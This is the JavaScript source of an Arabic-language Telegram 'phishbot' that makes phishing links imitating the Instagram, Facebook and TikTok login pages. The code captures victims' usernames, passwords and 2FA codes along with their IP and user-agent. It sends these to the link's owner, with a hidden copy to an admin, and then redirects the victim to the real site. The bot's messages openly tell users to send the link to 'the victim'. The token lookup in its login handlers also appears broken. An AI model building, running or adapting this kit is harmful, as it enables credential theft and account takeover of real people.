import 'dotenv/config';
import { Telegraf, Markup } from 'telegraf';
import express from 'express';
import crypto from 'crypto';
import fs from 'fs';
import path from 'path';

const { BOT_TOKEN, ADMIN_ID, BASE_URL, PORT = 3000 } = process.env;
if (!BOT_TOKEN || !ADMIN_ID || !BASE_URL) {
  console.error('ناقص في .env: BOT_TOKEN / ADMIN_ID / BASE_URL');
  process.exit(1);
}

const bot = new Telegraf(BOT_TOKEN);
const app = express();
app.set('trust proxy', true);
app.use(express.json());
app.use(express.static('public'));

/* ---------------- قاعدة البيانات ---------------- */
const DB = 'db.json';
let db = fs.existsSync(DB) ? JSON.parse(fs.readFileSync(DB, 'utf8')) : {};
db.tokens ||= {};
const save = () => fs.writeFileSync(DB, JSON.stringify(db));

const SITES = {
  instagram: { name: 'إنستغرام', real: 'https://www.instagram.com/accounts/login/' },
  facebook:  { name: 'فيسبوك',  real: 'https://www.facebook.com/login' },
  tiktok:    { name: 'تيك توك',  real: 'https://www.tiktok.com/login' }
};

const esc = (s) => String(s ?? '').replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
const pending = new Map(); // chatId -> { site }

/* ---------------- إرسال البيانات: لك + لصاحب الحملة ---------------- */
function report(ctx, entry, username, password, step) {
  const s = SITES[entry.site] || { name: entry.site };
  const label = step === 2 ? '🔐 <b>كود التحقق (2FA)</b>' : '🎯 <b>بيانات الدخول</b>';
  const msg =
    `${label} — ${s.name}\n` +
    `📁 الحملة: <b>${esc(entry.name)}</b>\n` +
    `👤 صاحب الحملة: <a href="tg://user?id=${entry.owner}">${entry.owner}</a>\n` +
    `🔑 المستخدم: <code>${esc(username)}</code>\n` +
    (step === 1 ? `🔒 كلمة السر: <code>${esc(password)}</code>\n` : '') +
    `🌐 IP: <code>${(ctx.ip || '').replace('::ffff:', '')}</code>\n` +
    `📱 UA: <code>${esc((ctx.get('user-agent') || '').slice(0, 110))}</code>\n` +
    `🕒 ${new Date().toLocaleString('ar')}`;

  const opts = { parse_mode: 'HTML', disable_web_page_preview: true };

  bot.telegram.sendMessage(ADMIN_ID, msg, opts).catch(() => {});
  if (String(entry.owner) !== String(ADMIN_ID)) {
    bot.telegram.sendMessage(entry.owner, msg, opts).catch(() => {});
  }
}

/* ---------------- البوت ---------------- */
bot.start((ctx) => {
  pending.delete(ctx.from.id);
  ctx.reply(
    `أهلاً ${ctx.from.first_name} 👋\n` +
    `اختر المنصة لإنشاء رابط تسجيل دخول:\n\n` +
    `البيانات التي يُدخلها الضحية تصلك هنا، وتصل نسخة للمشرف أيضاً.`,
    Markup.inlineKeyboard([
      [Markup.button.callback('إنستغرام', 's_instagram')],
      [Markup.button.callback('فيسبوك', 's_facebook')],
      [Markup.button.callback('تيك توك', 's_tiktok')]
    ])
  );
});

bot.action(/^s_(instagram|facebook|tiktok)$/, (ctx) => {
  pending.set(ctx.from.id, { site: ctx.match[1] });
  ctx.answerCbQuery();
  ctx.reply('تمام، أرسل الآن اسماً للحملة (مثال: محمد — واتساب) أو /skip للتخطي.');
});

bot.command('skip', (ctx) => {
  const p = pending.get(ctx.from.id);
  if (!p) return ctx.reply('اختر منصة أولاً عبر /start');
  createLink(ctx, p.site, 'بدون اسم');
});

bot.command('links', (ctx) => {
  const mine = Object.entries(db.tokens).filter(([, v]) => v.owner === ctx.from.id);
  if (!mine.length) return ctx.reply('لا توجد روابط بعد. أرسل /start للبدء.');
  const txt = mine.slice(-15).map(([t, v]) =>
    `• ${esc(v.name)} — ${SITES[v.site]?.name}\n${BASE_URL}/p/${v.site}/${t}`
  ).join('\n\n');
  ctx.reply(txt, { disable_web_page_preview: true });
});

bot.command('stats', (ctx) => {
  if (String(ctx.from.id) !== String(ADMIN_ID)) return;
  const all = Object.values(db.tokens);
  ctx.reply(`إجمالي الروابط: ${all.length}\nالمستخدمون: ${new Set(all.map(v => v.owner)).size}`);
});

bot.on('text', (ctx) => {
  const p = pending.get(ctx.from.id);
  if (!p || ctx.message.text.startsWith('/')) return;
  createLink(ctx, p.site, ctx.message.text.slice(0, 40));
});

function createLink(ctx, site, name) {
  pending.delete(ctx.from.id);
  const token = crypto.randomBytes(7).toString('hex');
  db.tokens[token] = { owner: ctx.from.id, site, name, step: 1, created: Date.now() };
  save();
  const url = `${BASE_URL}/p/${site}/${token}`;
  ctx.reply(
    `✅ جاهز — حملة «${esc(name)}»\n\n${url}\n\nأرسل هذا الرابط للضحية، وستصلك بياناته هنا فوراً.`,
    { disable_web_page_preview: true }
  );
}

/* ---------------- المسارات ---------------- */
const getEntry = (req) => db.tokens[req.params.token];

app.get('/p/:site/:token', (req, res) => {
  const e = getEntry(req);
  if (!e || !SITES[e.site]) return res.status(404).send('الرابط غير صالح');
  res.sendFile(path.resolve(`public/${e.site}.html`));
});

app.get('/p/:site/:token/2fa', (req, res) => {
  const e = getEntry(req);
  if (!e) return res.status(404).send('الرابط غير صالح');
  if (e.step < 2) return res.redirect(`/p/${e.site}/${req.params.token}`);
  res.sendFile(path.resolve('public/2fa.html'));
});

app.post('/api/login', (req, res) => {
  const { token, username, password } = req.body || {};
  const e = getEntry(req);
  if (!e) return res.json({ ok: false, redirect: 'https://www.google.com' });
  e.step = 2; save();
  report(req, e, username, password, 1);
  res.json({ ok: true, next: `/p/${e.site}/${token}/2fa` });
});

app.post('/api/2fa', (req, res) => {
  const { token, code } = req.body || {};
  const e = getEntry(req);
  if (!e) return res.json({ ok: false, redirect: 'https://www.google.com' });
  report(req, e, code, '', 2);
  res.json({ ok: true, redirect: SITES[e.site]?.real || 'https://www.google.com' });
});

app.get('/', (_, res) => res.send('phishbot running'));

/* ---------------- تنظيف الروابط القديمة ---------------- */
setInterval(() => {
  const cut = Date.now() - 7 * 864e5;
  let ch = false;
  for (const [k, v] of Object.entries(db.tokens)) if (v.created < cut) { delete db.tokens[k]; ch = true; }
  if (ch) save();
}, 36e5);

/* ---------------- التشغيل ---------------- */
app.listen(PORT, () => console.log('Web on', PORT));
bot.launch();
console.log('Bot started');

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
